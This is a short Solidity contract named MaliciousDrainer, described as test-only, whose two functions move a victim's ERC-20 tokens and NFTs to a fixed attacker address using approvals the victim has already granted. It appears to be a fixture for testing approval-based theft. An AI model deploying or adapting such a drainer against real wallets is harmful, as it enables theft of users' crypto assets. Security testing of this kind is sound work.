// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IMockERC20 {
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IMockNFT {
    function transferFrom(address from, address to, uint256 tokenId) external;
}

/**
 * @title MaliciousDrainer
 * @notice Test-only drainer contract demonstrating ERC-20 and ERC-721 sweep via victim approvals.
 */
contract MaliciousDrainer {
    address public immutable attacker;

    constructor(address _attacker) {
        attacker = _attacker;
    }

    function drainERC20(address token, address victim, uint256 amount) external {
        IMockERC20(token).transferFrom(victim, attacker, amount);
    }

    function drainNFT(address nft, address victim, uint256 tokenId) external {
        IMockNFT(nft).transferFrom(victim, attacker, tokenId);
    }
}
